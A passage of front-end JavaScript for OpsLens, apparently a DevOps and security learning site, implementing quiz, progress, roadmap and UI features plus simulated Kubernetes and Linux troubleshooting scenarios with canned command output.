function toolsOpen(){ovOpen('<button class="btn ov-x" type="button" data-ovx="1">Close</button><h2>Practice and tools</h2><p>Test yourself, export your progress or get a cheat sheet for a whole track.</p><div style="display:grid;gap:8px"><button class="btn" type="button" data-chs="quiz">Challenge: 10 random questions, 20 seconds each, no hints</button><button class="btn" type="button" data-chs="drill">Log drills: 7 blue-team scenarios</button><button class="btn" type="button" data-bf="1">Break and fix: 40 broken setups to diagnose</button><button class="btn" type="button" id="expBtn">Progress report</button><button class="btn" type="button" data-weak="1">Weak topics</button><div><label>Track cheat sheet <select id="trkSel" aria-label="Choose a track">'+TRACKS.map(function(t){return '<option value="'+t.id+'">'+esc(t.name)+'</option>'}).join('')+'</select></label> <button class="btn" type="button" id="trkBtn">Open</button></div></div>','Practice and tools')}
document.addEventListener('click',function(e){var t=e.target.closest&&e.target.closest('button');if(!t)return;var d=t.dataset;
  if(d.tools){toolsOpen();return}
  if(d.chs){chStart(d.chs);return}
  if(d.cho!=null){chAnswer(+d.cho);return}
  if(d.chn){CH.i++;chShow();return}
  if(t.id==='expBtn'){var tx=exportText();ovOpen('<button class="btn ov-x" type="button" data-ovx="1">Close</button><h2>Progress report</h2><pre id="expTx" style="white-space:pre-wrap">'+esc(tx)+'</pre><div style="display:flex;gap:8px;flex-wrap:wrap"><button class="btn" type="button" id="expCopy">Copy as text</button><button class="btn" type="button" id="expDl">Download .txt</button></div><p class="muted">Download works on the hosted site, not inside the artifact viewer.</p>','Progress report');return}
  if(t.id==='expCopy'){copyTxt(exportText(),t);return}
  if(t.id==='expDl'){try{var b=new Blob([exportText()],{type:'text/plain'}),a=document.createElement('a');a.href=URL.createObjectURL(b);a.download='opslens-progress.txt';document.body.appendChild(a);a.click();a.remove()}catch(x){t.textContent='Use Copy instead'}return}
  if(t.id==='trkBtn'){var id=$('#trkSel').value;ovOpen('<button class="btn ov-x" type="button" data-ovx="1">Close</button><div class="cheat" id="cheatBody">'+trackCheatHTML(id)+'</div><div style="display:flex;gap:8px;margin-top:10px;flex-wrap:wrap"><button class="btn" type="button" id="trkPrint" data-trk2="'+id+'">Print or save as PDF</button><button class="btn" type="button" id="chCopy">Copy as text</button></div>','Track cheat sheet');return}
  if(t.id==='trkPrint'){$('#printdoc').innerHTML='<div class="cheat">'+trackCheatHTML(d.trk2)+'</div>';try{window.print()}catch(x){}return}
});
var _rh3=renderHome;renderHome=function(){_rh3();var h=document.querySelector('#home .hextra');if(h&&!h.querySelector('[data-tools]'))h.insertAdjacentHTML('beforeend','<button class="btn" type="button" data-tools="1">Challenge and tools</button>')};


function weakList(){var r=revGet(),c={};Object.keys(r).forEach(function(k){var id=k.split(':')[0];c[id]=(c[id]||0)+1});return Object.keys(c).map(function(id){var L=LESSONS.filter(function(x){return x.id===id})[0];return L?{id:id,n:c[id],name:L.name}:null}).filter(Boolean).sort(function(a,b){return b.n-a.n})}
document.addEventListener('click',function(e){var t=e.target.closest&&e.target.closest('button');if(!t)return;var d=t.dataset;
  if(d.weak){var w=weakList();ovOpen('<button class="btn ov-x" type="button" data-ovx="1">Close</button><h2>Weak topics</h2>'+(w.length?'<p>Lessons where you missed quiz questions, most misses first. Open one to revisit it.</p><ul style="list-style:none;padding:0">'+w.map(function(x){return '<li style="margin:6px 0"><button class="btn" type="button" data-wk="'+x.id+'">'+esc(x.name)+' · '+x.n+' missed</button></li>'}).join('')+'</ul>':'<p>No misses recorded yet. Take a lesson quiz and anything you get wrong shows up here.</p>'),'Weak topics');return}
  if(d.wk){ovClose();trackSel=null;try{renderNav2()}catch(x){}pick(d.wk,0);return}
});
/* ---- design pass: start path, mobile picker, collapsible rows, levels, track progress, label fit, terminal polish, outcomes ---- */
var LEVEL={python:'Intermediate',labs:'Intermediate',devops:'Beginner',compose:'Intermediate',k8sprod:'Advanced',cloud:'Beginner',actions:'Intermediate',ansible:'Intermediate',deploy:'Advanced',observe:'Intermediate',sre:'Advanced',devsecops:'Advanced',arch:'Advanced',git:'Beginner',docker:'Beginner',kubernetes:'Intermediate',ec2:'Beginner',s3:'Beginner',scaling:'Intermediate',pipeline:'Intermediate',network:'Beginner',terraform:'Intermediate',monitoring:'Intermediate',iam:'Intermediate',linux:'Beginner',files:'Beginner',fhs:'Beginner',perms:'Beginner',accounts:'Intermediate',tls:'Intermediate',logs:'Intermediate',ir:'Intermediate',netsec:'Intermediate',hardening:'Intermediate',owasp:'Intermediate',attack:'Advanced',bash:'Intermediate'};
var OUTCOME={python:'Write safe scripts that read logs, call APIs and automate cloud tasks.',labs:'Finish six hands-on projects that prove your DevOps skills.',devops:'Explain the DevOps lifecycle and plan your learning path.',compose:'Write a Dockerfile and run a multi-container app with Compose.',k8sprod:'Deploy and debug an app on Kubernetes with probes and Helm.',cloud:'Design a simple VPC and choose the right cloud services.',actions:'Build a CI pipeline in GitHub Actions with safe secrets.',ansible:'Configure servers with an Ansible playbook.',deploy:'Choose a release strategy and roll back safely.',observe:'Build dashboards and alerts from metrics, logs and traces.',sre:'Set SLOs and run a calm, blameless incident.',devsecops:'Add security scans and secret handling to a pipeline.',arch:'Explain microservices, queues and resilience patterns.',git:'Commit, branch and merge without fear.',docker:'Build and run a container and explain what is inside it.',kubernetes:'Explain pods, deployments and services and read a cluster.',ec2:'Launch and secure a virtual server.',s3:'Store files safely and control who can read them.',scaling:'Choose how to handle more traffic.',pipeline:'Read a CI/CD pipeline and say where it can fail.',network:'Trace a request from browser to server.',terraform:'Describe infrastructure as code and plan a change.',monitoring:'Pick the metrics and alerts that matter.',iam:'Write least-privilege access rules.',linux:'Move around a Linux server and run core commands.',files:'Find, copy, search and compare files confidently.',fhs:'Know what every standard Linux folder is for.',perms:'Read any ls -l line and fix permissions safely.',accounts:'Read passwd, shadow and group files and manage users.',tls:'Check a certificate and explain a TLS handshake.',logs:'Spot a brute force attack in auth.log.',ir:'Contain a compromised host and keep the evidence.',netsec:'Read ports, DNS and a packet capture like an analyst.',hardening:'Secure a Linux server step by step.',owasp:'Recognise web attacks in an access log.',attack:'Map an incident to ATT&CK techniques.',bash:'Write a safe script that reads logs and reports.'};
var SOCPATH=['linux','logs','netsec','owasp','attack','ir'];
function lvBadge(id){var l=LEVEL[id];return l?'<span class="lvb lv-'+l.charAt(0).toLowerCase()+'" title="Difficulty: '+l+'">'+l+'</span>':''}
function lessonPct(id){var L=lessonById(id);return L?Math.round(((seen[id]||[]).length)/L.steps.length*100):0}
function nextUp(ids){var dn=lessonDone();for(var i=0;i<ids.length;i++){if(dn[ids[i]]==null)return ids[i]}return null}
function startHTML(){
  var dn=lessonDone();
  var cards=TRACKS.map(function(t){var n=nextUp(t.ids),L=n&&lessonById(n),k=t.ids.filter(function(i){return dn[i]!=null}).length;
    return '<div class="nu"><span class="nu-t">'+esc(t.name)+' · '+k+'/'+t.ids.length+'</span>'+(L?'<b>'+esc(L.name)+'</b><span>'+esc(OUTCOME[n]||L.blurb)+'</span><button class="btn go" type="button" data-lesson="'+n+'"><span>'+(lessonPct(n)?'Continue':'Start')+'</span><span aria-hidden="true">→</span></button>':'<b>Track complete</b><span>All quizzes done. Try the challenge mode.</span>')+'</div>'}).join('');
  var path='<ol class="soc" aria-label="SOC analyst path">'+SOCPATH.map(function(i,k){var L=lessonById(i);return '<li><button class="btn'+(dn[i]!=null?' done':'')+'" type="button" data-lesson="'+i+'"><span aria-hidden="true">'+(dn[i]!=null?'✓':(k+1))+'</span> '+esc(L.name)+'</button></li>'}).join('')+'</ol>';
  return '<h2 class="hh">Start here</h2><div class="nugrid">'+cards+'</div><div class="socbox"><b>SOC analyst path</b><span>One lesson at a time, in this order. Each links to the next skill an analyst needs.</span>'+path+'</div>'}
var _rh4=renderHome;renderHome=function(){
  _rh4();var h=$('#home');if(!h)return;var hh=h.querySelector('.hh');
  if(hh&&!h.querySelector('.nugrid'))hh.insertAdjacentHTML('beforebegin',startHTML());
  /* level badges on cards */
  [].forEach.call(h.querySelectorAll('.scard[data-lesson]'),function(c){if(!c.querySelector('.lvb')){var m=c.querySelector('.sc-meta,.meta,small');(m||c).insertAdjacentHTML('beforeend',lvBadge(c.getAttribute('data-lesson')))}});
  /* weak badge */
  var w=weakList().length,tb=h.querySelector('[data-tools]');if(tb&&w&&!tb.querySelector('.wk'))tb.insertAdjacentHTML('beforeend',' <span class="wk" aria-label="'+w+' weak topics">'+w+'</span>');
};
/* mobile lesson picker */
function pickerSync(){var s=$('#lessonPick');if(!s)return;var id=cur&&cur.id;if(id&&s.value!==id)s.value=id}
(function(){var hd=$('#lessons');if(!hd||$('#lessonPick'))return;
  hd.insertAdjacentHTML('beforebegin','<label class="lpick" aria-label="Choose a lesson"><span class="sr">Lesson</span><select id="lessonPick">'+TRACKS.map(function(t){return '<optgroup label="'+esc(t.name)+'">'+t.ids.map(function(i){var L=lessonById(i);return L?'<option value="'+i+'">'+esc(L.name)+'</option>':''}).join('')+'</optgroup>'}).join('')+'</select></label>');
  $('#lessonPick').addEventListener('change',function(){trackSel=null;pick(this.value,0);try{renderNav2()}catch(x){}})})();
/* rows: collapsible + commands only */
var _rc5=renderCard;renderCard=function(){
  _rc5();var fr=document.querySelector('#card .frows');if(!fr)return;
  var open=lsGet('rowsopen',window.innerWidth>760?1:0);
  fr.insertAdjacentHTML('beforebegin','<div class="rowtools"><button class="btn" type="button" data-rt="all" aria-pressed="'+(open?'true':'false')+'">'+(open?'Collapse all':'Expand all')+'</button><button class="btn" type="button" data-rt="cmd" aria-pressed="false">Commands only</button></div>');
  [].forEach.call(fr.querySelectorAll('.frow'),function(r,i){var b=r.querySelector('b');b.setAttribute('role','button');b.setAttribute('tabindex','0');var o=open||i===0;r.classList.toggle('open',o);b.setAttribute('aria-expanded',o?'true':'false')});
  var lv=$('#ltitle p');if(lv&&cur&&!$('#ltitle .lvb')){lv.insertAdjacentHTML('afterend','<p class="outc"><b>You will be able to:</b> '+esc(OUTCOME[cur.id]||'')+' '+lvBadge(cur.id)+'</p>')}
};
function rowToggle(b){var r=b.closest('.frow');if(!r)return;var o=!r.classList.contains('open');r.classList.toggle('open',o);b.setAttribute('aria-expanded',o?'true':'false')}
document.addEventListener('click',function(e){var b=e.target.closest&&e.target.closest('.frow>b');if(b){rowToggle(b);return}
  var t=e.target.closest&&e.target.closest('[data-rt]');if(!t)return;var fr=document.querySelector('#card .frows');if(!fr)return;
  if(t.dataset.rt==='cmd'){var on=fr.classList.toggle('cmd');t.setAttribute('aria-pressed',on?'true':'false');if(on)[].forEach.call(fr.querySelectorAll('.frow'),function(r){r.classList.add('open')});return}
  var pr=t.getAttribute('aria-pressed')==='true',n=!pr;[].forEach.call(fr.querySelectorAll('.frow'),function(r){r.classList.toggle('open',n);r.querySelector('b').setAttribute('aria-expanded',n?'true':'false')});t.setAttribute('aria-pressed',n?'true':'false');t.textContent=n?'Collapse all':'Expand all';lsSet('rowsopen',n?1:0)});
document.addEventListener('keydown',function(e){if((e.key==='Enter'||e.key===' ')&&e.target.matches&&e.target.matches('.frow>b')){e.preventDefault();rowToggle(e.target)}});
/* level in lesson header on non-row steps too */
var _rc6=renderCard;renderCard=function(){_rc6();if(cur&&!$('#ltitle .outc')){var lv=$('#ltitle p');if(lv)lv.insertAdjacentHTML('afterend','<p class="outc"><b>You will be able to:</b> '+esc(OUTCOME[cur.id]||'')+' '+lvBadge(cur.id)+'</p>')}pickerSync()};
/* track progress under pills */
var _rn3=renderNav2;renderNav2=function(){_rn3();[].forEach.call(document.querySelectorAll('#lessons .tab.trk'),function(p){var T=TRACKS.filter(function(t){return t.id===p.dataset.trk})[0];if(!T||p.querySelector('.tp'))return;var tot=0,sn=0;T.ids.forEach(function(i){var L=lessonById(i);if(L){tot+=L.steps.length;sn+=(seen[i]||[]).length}});var pc=tot?Math.round(sn/tot*100):0;p.insertAdjacentHTML('beforeend','<i class="tp" aria-hidden="true"><u style="width:'+pc+'%"></u></i>');p.title=T.name+' · '+pc+'% explored'})};
/* keep label inside the diagram */
function fitLabels(){var s=$('#svg');if(!s)return;var vb=s.viewBox.baseVal,r=s.getBoundingClientRect();if(!r.width||!vb.width)return;var k=vb.width/r.width;
  [].forEach.call(s.querySelectorAll('text'),function(t){if(t.dataset.fit)return;var b=t.getBoundingClientRect();if(!b.width)return;var l=(b.left-r.left)*k,rt=(b.right-r.left)*k,dx=0;if(l<6)dx=6-l;else if(rt>vb.width-6)dx=(vb.width-6)-rt;if(dx){t.setAttribute('transform',(t.getAttribute('transform')||'')+' translate('+dx.toFixed(1)+',0)');t.dataset.fit=1}})}
var _rs3=renderStage;renderStage=function(a){_rs3(a);setTimeout(fitLabels,60);setTimeout(fitLabels,400)};
/* terminal polish */
var _th3=termHTML;termHTML=function(id){var h=_th3(id),T=TERMS[id],st=TS[id]||{i:0};if(!T)return h;var pc=Math.round(Math.min(st.i,T.tasks.length)/T.tasks.length*100);return h.replace('</div><div class="term-q">','</div><div class="term-bar" aria-hidden="true"><i style="width:'+pc+'%"></i></div><div class="term-q">')};
var _tr3=termRun;termRun=function(v){var id=$('#term')&&$('#term').dataset.t,b=TS[id]?TS[id].i:0;_tr3(v);var n=TS[id]?TS[id].i:0,t=$('#term');if(t&&n>b){t.classList.add('flash');setTimeout(function(){t&&t.classList.remove('flash')},700)}};
document.addEventListener('click',function(e){var t=e.target;if(t&&t.id==='termHint'){setTimeout(function(){var l=$('#termLog');if(l&&!$('#termCopy')){var tk=TERMS[$('#term').dataset.t].tasks[TS[$('#term').dataset.t].i];if(tk)l.insertAdjacentHTML('afterend','<button class="btn" type="button" id="termCopy" data-cp="'+esc(tk.hint)+'">Copy hint</button>')}},0)}
  if(t&&t.id==='termCopy'){copyTxt(t.dataset.cp,t)}});

/* ---- modern pass: hero, track groups, step bar, copy buttons, confetti, about, share card, recents ---- */
var RECENT=lsGet('recent',[]);
function trackProg(T){var tot=0,sn=0,dn=lessonDone(),q=0;T.ids.forEach(function(i){var L=lessonById(i);if(L){tot+=L.steps.length;sn+=(seen[i]||[]).length;if(dn[i]!=null)q++}});return{pct:tot?Math.round(sn/tot*100):0,q:q,n:T.ids.length}}
function ringHTML(p){return '<span class="ring" style="--p:'+p+'" role="img" aria-label="'+p+' percent explored"><b>'+p+'%</b></span>'}
var _rh5=renderHome;renderHome=function(){
  _rh5();var h=$('#home');if(!h)return;
  var ht=h.querySelector('.hero h1');if(ht)ht.textContent='Learn DevOps and security by watching it work';
  var hp=h.querySelector('.hero-l>p');if(hp)hp.textContent='Animated 3D lessons, a hands-on terminal and quick quizzes. Free, in your browser, no sign-up.';
  var hs=h.querySelector('.hero-stats');
  if(hs&&!h.querySelector('.livedemo'))hs.insertAdjacentHTML('afterend','<div class="livedemo" aria-hidden="true"><span>Browser</span><i class="lane"><b class="pk p1"></b><b class="pk p2"></b><b class="pk p3 bad"></b></i><span class="fw">Firewall</span><i class="lane l2"><b class="pk p1"></b><b class="pk p2"></b></i><span>Server</span></div>');
  /* group the learn grid by track */
  var gr=h.querySelector('.sgrid');
  if(gr&&!h.querySelector('.tgroup')){
    var cards={};[].forEach.call(gr.querySelectorAll('.scard'),function(c){var k=c.getAttribute('data-lesson')||(c.hasAttribute('data-maws')?'__aws':c.hasAttribute('data-mlnxo')?'__lnx':null);if(k)cards[k]=c});
    var out='',hold=document.createDocumentFragment(),wrap=document.createElement('div');
    TRACKS.forEach(function(T){var pr=trackProg(T),ids=T.ids.slice();if(T.id==='devops')ids.push('__aws');if(T.id==='linux')ids.unshift('__lnx');
      var sec=document.createElement('section');sec.className='tgroup';sec.setAttribute('aria-label',T.name);
      sec.innerHTML='<header class="tgh">'+ringHTML(pr.pct)+'<div><h3>'+esc(T.name)+'</h3><span>'+pr.q+' of '+pr.n+' quizzes done · '+pr.pct+'% explored</span></div></header><div class="sgrid"></div>';
      var g=sec.querySelector('.sgrid');ids.forEach(function(k){if(cards[k])g.appendChild(cards[k])});wrap.appendChild(sec)});
    gr.parentNode.replaceChild(wrap,gr);
    while(wrap.firstChild)wrap.parentNode.insertBefore(wrap.firstChild,wrap);wrap.remove();
  }
  var soc=h.querySelector('.socbox');if(soc&&!soc.querySelector('[data-share]'))soc.insertAdjacentHTML('beforeend','<button class="btn" type="button" data-share="1" style="margin-top:10px">Make my progress card</button>');
};
/* sticky step bar */
(function(){var b=document.createElement('div');b.id='stepbar';b.setAttribute('role','toolbar');b.setAttribute('aria-label','Step controls');b.hidden=true;document.body.appendChild(b)})();
function barSync(){var b=$('#stepbar');if(!b)return;var ok=!hmOn&&cur&&!qzOn&&!labOn&&!gpOn&&!gameOn&&!$('.ov.on,.ov[open],#ov:not([hidden])');if(!ok){b.hidden=true;return}
  var n=cur.steps.length,i=idx;b.hidden=false;
  b.innerHTML='<button class="btn" type="button" data-sb="-1"'+(i<=0?' disabled':'')+' aria-label="Previous step">←</button><span class="sbd" aria-label="Step '+(i+1)+' of '+n+'">'+cur.steps.map(function(s,k){return '<i class="'+(k===i?'on':(seen[cur.id]||[]).indexOf(k)>=0?'seen':'')+'"></i>'}).join('')+'</span><span class="sbt">Step '+(i+1)+' / '+n+' · use ← →</span><button class="btn go" type="button" data-sb="1"'+(i>=n-1?' disabled':'')+' aria-label="Next step">→</button>'}
document.addEventListener('click',function(e){var t=e.target.closest&&e.target.closest('[data-sb]');if(t&&cur){var j=idx+(+t.dataset.sb);if(j>=0&&j<cur.steps.length)pick(cur.id,j)}});
/* per-lesson additions */
var _rc7=renderCard;renderCard=function(){
  _rc7();
  if(cur){RECENT=[cur.id].concat(RECENT.filter(function(x){return x!==cur.id})).slice(0,6);lsSet('recent',RECENT)}
  var oc=$('#ltitle .outc');if(oc&&!oc.querySelector('[data-cheatl]'))oc.insertAdjacentHTML('beforeend',' <button class="btn sm" type="button" data-cheatl="1">Cheat sheet</button>');
  [].forEach.call(document.querySelectorAll('#card .frow'),function(r){var dd=r.querySelectorAll('dd')[1];if(dd&&!dd.querySelector('.cpb')){dd.classList.add('cmdc');var txt=dd.textContent;if(/^No command here/.test(txt)||!txt.trim()){dd.classList.add('nocmd');return}if(txt.indexOf('\n')>=0){dd.classList.add('ml');var dl=dd.parentNode;if(dl&&dl.classList)dl.classList.add('ml')}dd.insertAdjacentHTML('beforeend',' <button class="cpb" type="button" data-cpt aria-label="Copy example">Copy</button>');dd.querySelector('.cpb').dataset.t=txt.replace(/^nano [^\n]+\n\n/,'').replace(/Copy$/,'').replace(/\s+$/,'')}});
  barSync();
};
document.addEventListener('click',function(e){var t=e.target.closest&&e.target.closest('button');if(!t)return;
  if(t.dataset.cheatl){cheatOpen();return}
  if(t.hasAttribute('data-cpt')){copyTxt(t.dataset.t,t);return}
  if(t.dataset.about){aboutOpen();return}
  if(t.dataset.share){shareCard();return}
  setTimeout(barSync,50)});
/* confetti on quiz completion */
function confetti(){if(reduce)return;var c=document.createElement('div');c.className='confetti';c.setAttribute('aria-hidden','true');var cols=['#ff8a1f','#3f8fd0','#2fae78','#f2c744','#ff5f6d'];
  for(var i=0;i<46;i++){var s=document.createElement('i');s.style.cssText='left:'+(Math.random()*100)+'%;background:'+cols[i%5]+';animation-delay:'+(Math.random()*.4)+'s;--dx:'+((Math.random()-.5)*160)+'px;--r:'+(Math.random()*720)+'deg';c.appendChild(s)}
  document.body.appendChild(c);setTimeout(function(){c.remove()},2200)}
var _rq3=renderQuizCard;renderQuizCard=function(){_rq3();if(QZ&&QZ.done&&!QZ._cf){QZ._cf=1;if(QZ.score>=2)confetti()}barSync()};
/* about */
function aboutOpen(){ovOpen('<button class="btn ov-x" type="button" data-ovx="1">Close</button><h2>About OpsLens</h2><p>OpsLens is a free study site I built while moving from operations into cybersecurity and DevOps. Every lesson turns an idea into an animated diagram, a short table of commands and a quick quiz.</p><p>It covers cloud and DevOps, Linux and security analysis, from Git and Docker to logs, ATT&amp;CK and incident response. Progress is saved only in your browser.</p><p><b>Sources.</b> OWASP Top 10 (2021 edition), MITRE ATT&amp;CK Enterprise, vendor and distribution documentation. Always check owasp.org and attack.mitre.org for the latest versions.</p><p><a href="https://github.com/Alpha1ne/OpsLens" target="_blank" rel="noopener">View the project on GitHub</a></p>','About')}
/* progress card image */
function shareCard(){
  var dn=lessonDone(),k=Object.keys(dn).length,tot=0,sn=0;LESSONS.forEach(function(L){tot+=L.steps.length;sn+=(seen[L.id]||[]).length});
  var soc=SOCPATH.filter(function(i){return dn[i]!=null}).length,nm=lsGet('name','');
  var c=document.createElement('canvas');c.width=1200;c.height=630;var x=c.getContext('2d');
  var g=x.createLinearGradient(0,0,1200,630);g.addColorStop(0,'#08111a');g.addColorStop(1,'#122436');x.fillStyle=g;x.fillRect(0,0,1200,630);
  x.fillStyle='#ff8a1f';x.fillRect(70,70,8,150);x.fillStyle='#e6f6f3';x.font='700 56px Arial';x.fillText('OpsLens',100,120);x.font='400 28px Arial';x.fillStyle='#8fa9b3';x.fillText('Learning progress'+(nm?' · '+nm:''),100,170);
  x.fillStyle='#e6f6f3';x.font='700 120px Arial';x.fillText(Math.round(sn/tot*100)+'%',70,360);x.font='400 30px Arial';x.fillStyle='#8fa9b3';x.fillText('of '+tot+' steps explored',70,405);
  x.fillStyle='#e6f6f3';x.font='700 44px Arial';x.fillText(k+' / '+LESSONS.length+' quizzes passed',70,490);x.fillText('SOC path: '+soc+' / '+SOCPATH.length,70,550);
  SOCPATH.forEach(function(i,n){x.fillStyle=dn[i]!=null?'#2fae78':'#2b3d4d';x.fillRect(640+n*88,430,76,76);x.fillStyle='#fff';x.font='700 28px Arial';x.fillText(String(n+1),668+n*88,480)});
  x.fillStyle='#8fa9b3';x.font='400 24px Arial';x.fillText('opslens-nine.vercel.app',640,570);
  var url=c.toDataURL('image/png');
  ovOpen('<button class="btn ov-x" type="button" data-ovx="1">Close</button><h2>My progress card</h2><img src="'+url+'" alt="OpsLens progress card" style="width:100%;border-radius:12px"><p class="muted">Press and hold the image to save it, or use the button on the hosted site.</p><a class="btn" download="opslens-progress.png" href="'+url+'">Download PNG</a>','Progress card')}
/* recent lessons first in empty search */
document.addEventListener('keydown',function(e){if(e.key==='Escape'){setTimeout(barSync,50)}});


var DEVPATH=[['Foundations',['devops','git','linux','python']],['Build and ship',['docker','compose','pipeline','actions']],['Cloud and IaC',['cloud','network','terraform','ansible']],['Orchestrate',['kubernetes','k8sprod','deploy']],['Operate',['monitoring','observe','sre']],['Secure and scale',['iam','devsecops','scaling','arch']],['Prove it',['labs']]];
var _rh6=renderHome;renderHome=function(){_rh6();var h=$('#home');if(!h||h.querySelector('.devbox'))return;var dn=lessonDone(),box=h.querySelector('.socbox');if(!box)return;
  var html='<div class="socbox devbox"><b>DevOps roadmap: beginner to expert</b><span>Seven stages. Finish a stage, then build a small project before moving on.</span>'+DEVPATH.map(function(st,k){return '<div class="stg"><b>'+(k+1)+'. '+esc(st[0])+'</b><ol class="soc">'+st[1].map(function(i){var L=lessonById(i);return L?'<li><button class="btn'+(dn[i]!=null?' done':'')+'" type="button" data-lesson="'+i+'"><span aria-hidden="true">'+(dn[i]!=null?'✓':'·')+'</span> '+esc(L.name)+'</button></li>':''}).join('')+'</ol></div>'}).join('')+'</div>';
  box.insertAdjacentHTML('beforebegin',html)};

/* ---- break and fix scenarios ---- */
var BF=[
{id:'crash',name:'Pod keeps restarting',tag:'Kubernetes',sym:'The api pod shows CrashLoopBackOff and users get errors. Find out why it keeps dying and fix it.',
 cmds:[
 [/^kubectl get pods?$/,'NAME                   READY   STATUS             RESTARTS      AGE\napi-6d9c7b5f4d-x2k8q   0/1     CrashLoopBackOff   6 (48s ago)   9m'],
 [/^kubectl describe pods?( api\S*)?$/,'Name:           api-6d9c7b5f4d-x2k8q\nContainers:\n  api:\n    State:          Waiting (CrashLoopBackOff)\n    Last State:     Terminated\n      Reason:       OOMKilled\n      Exit Code:    137\n    Limits:\n      memory:  64Mi\n    Requests:\n      memory:  64Mi'],
 [/^kubectl logs( -p)? ?(pod\/)?api\S*( -p)?$/,'Listening on :3000\nloading product cache...\n(log ends with no error: the process was killed from outside)'],
 [/^kubectl top pods?$/,'NAME                   CPU(cores)   MEMORY(bytes)\napi-6d9c7b5f4d-x2k8q   12m          63Mi']],
 fix:[[/^kubectl set resources (deploy|deployment)[\/ ]api .*--limits=memory=\d+(Mi|Gi)/,'deployment.apps/api resource requirements updated\nnew pod api-7b8c9d6f5-m4n2p is Running (1/1)']],
 hints:['Start with kubectl get pods, then describe the pod and read Last State.','Reason OOMKilled with exit code 137 means the container went over its memory limit and the kernel killed it.','Raise the limit: kubectl set resources deployment/api --limits=memory=256Mi'],
 why:'Exit code 137 is 128 + signal 9 (SIGKILL). With Reason OOMKilled, the 64Mi limit was too small for the product cache. The app log showed no error because the kernel killed it. In real life, measure real usage first (kubectl top, your metrics) and set requests and limits from that, rather than guessing.'},
{id:'pull',name:'Image will not pull',tag:'Kubernetes',sym:'You deployed a new version of the web app. The pod is stuck in ImagePullBackOff.',
 cmds:[
 [/^kubectl get pods?$/,'NAME                   READY   STATUS             RESTARTS   AGE\nweb-5c8d7f6b9-q7w2e    0/1     ImagePullBackOff   0          3m'],
 [/^kubectl describe pods?( web\S*)?$/,'Containers:\n  web:\n    Image:  nginx:1.277\nEvents:\n  Warning  Failed  Failed to pull image "nginx:1.277": manifest for nginx:1.277 not found\n  Warning  Failed  Error: ErrImagePull\n  Normal   BackOff Back-off pulling image "nginx:1.277"'],
 [/^kubectl get (deploy|deployment)( web)? -o (yaml|wide)$/,'  image: nginx:1.277\n  imagePullPolicy: IfNotPresent'],
 [/^kubectl rollout status (deploy|deployment)[\/ ]web$/,'Waiting for deployment "web" rollout to finish: 1 old replicas are pending termination...']],
 fix:[[/^kubectl set image (deploy|deployment)[\/ ]web web=nginx:1\.2[0-9]+(\.\d+)?(-\w+)?$/,'deployment.apps/web image updated\npod web-6f7d8c9b4-k3j2h is Running (1/1)']],
 hints:['kubectl describe pod shows the real reason in the Events section.','The event says manifest for nginx:1.277 not found. That tag does not exist, so it is a typo.','Set a real tag: kubectl set image deployment/web web=nginx:1.27'],
 why:'ImagePullBackOff means Kubernetes cannot get the image: a wrong name or tag, a private registry without an imagePullSecret, or a network problem. The Events section in describe names the cause. Pin exact tags (never rely on latest) and let CI check that the tag exists before deploying.'},
{id:'disk',name:'Disk is full',tag:'Linux',sym:'The app cannot write files and logins are slow. Someone says "No space left on device". Find what filled the disk and free space safely.',
 cmds:[
 [/^df -h$/,'Filesystem      Size  Used Avail Use% Mounted on\n/dev/sda1        40G   40G     0 100% /\ntmpfs           2.0G     0  2.0G   0% /dev/shm'],
 [/^df -i$/,'Filesystem      Inodes  IUsed   IFree IUse% Mounted on\n/dev/sda1      2621440 184220 2437220    8% /'],
 [/^du -(x)?h --max-depth=1 \/ ?(\| ?sort -h)?$|^du -(sh|xh|hx) \/\*$/,'1.2G    /usr\n2.1G    /home\n33G     /var\n40G     /'],
 [/^du -(x)?h --max-depth=1 \/var ?(\| ?sort -h)?$/,'210M    /var/lib\n32G     /var/log\n33G     /var'],
 [/^ls -(lhS|lSh|lah|lh)( \/var\/log)?$/,'-rw-r--r-- 1 root root  31G Nov 18 09:12 app.log\n-rw-r----- 1 syslog adm  410M Nov 18 09:12 syslog\n-rw-r----- 1 syslog adm   52M Nov 17 06:25 auth.log'],
 [/^lsof \+L1$|^lsof \| grep deleted$/,'(no deleted files are held open)']],
 fix:[[/^(truncate -s 0|: ?>|> ?|cat \/dev\/null >) ?\/var\/log\/app\.log$/,'/var/log/app.log is now 0 bytes\nFilesystem      Size  Used Avail Use% Mounted on\n/dev/sda1        40G  9.0G   29G  24% /'],
      [/^logrotate -f \/etc\/logrotate\.conf$/,'rotating app.log, compressing old logs...\nFilesystem      Size  Used Avail Use% Mounted on\n/dev/sda1        40G  9.5G   29G  25% /']],
 fixMode:'any',
 hints:['Run df -h to see which filesystem is full, then work down with du.','du -xh --max-depth=1 / shows the biggest folder. Repeat inside it (/var, then /var/log).','One log file is 31G. Empty it without deleting the file: truncate -s 0 /var/log/app.log. Then set up logrotate so it cannot happen again.'],
 why:'Do not rm a log file a program still has open: the space is not freed until the program closes it. Truncating (truncate -s 0) empties it in place. The real fix is log rotation (logrotate or journald limits) plus an alert at 80% disk. Also check df -i, because running out of inodes gives the same error.'},
{id:'nginx',name:'nginx will not start',tag:'Linux',sym:'After a reboot the website is down. systemctl start nginx fails. Find the cause and bring nginx up.',
 cmds:[
 [/^systemctl status nginx$/,'● nginx.service - A high performance web server\n   Active: failed (Result: exit-code)\n  Process: ExecStart=/usr/sbin/nginx (code=exited, status=1/FAILURE)'],
 [/^journalctl -(xe)?u nginx( -n \d+)?( --no-pager)?$|^journalctl -u nginx( -xe)?$|^journalctl -xeu nginx$/,'nginx[812]: nginx: [emerg] bind() to 0.0.0.0:80 failed (98: Address already in use)\nsystemd[1]: nginx.service: Failed with result \'exit-code\'.'],
 [/^nginx -t$/,'nginx: the configuration file /etc/nginx/nginx.conf syntax is ok\nnginx: configuration file /etc/nginx/nginx.conf test is successful'],
 [/^(ss|netstat) -(tlnp|tulpn|ltnp|plnt|tlpn)( \| grep :?80)?$/,'LISTEN 0 511 *:80 *:*  users:(("apache2",pid=640,fd=4))'],
 [/^lsof -i :80$/,'apache2  640 root  4u  IPv6  TCP *:http (LISTEN)'],
 [/^ps aux \| grep (apache2|nginx)$/,'root  640  0.0  0.4 /usr/sbin/apache2 -k start']],
 fix:[[/^systemctl (stop|disable --now) apache2$/,'apache2 stopped (and disabled if you used --now)'],
      [/^systemctl start nginx$/,'nginx started. Active: active (running)']],
 hints:['Read the real error with journalctl -xeu nginx, not just the status line.','The error is Address already in use on port 80. Another program already listens there. ss -tlnp shows which one.','apache2 owns port 80. Stop it (and disable it so the reboot does not repeat this): systemctl disable --now apache2, then systemctl start nginx.'],
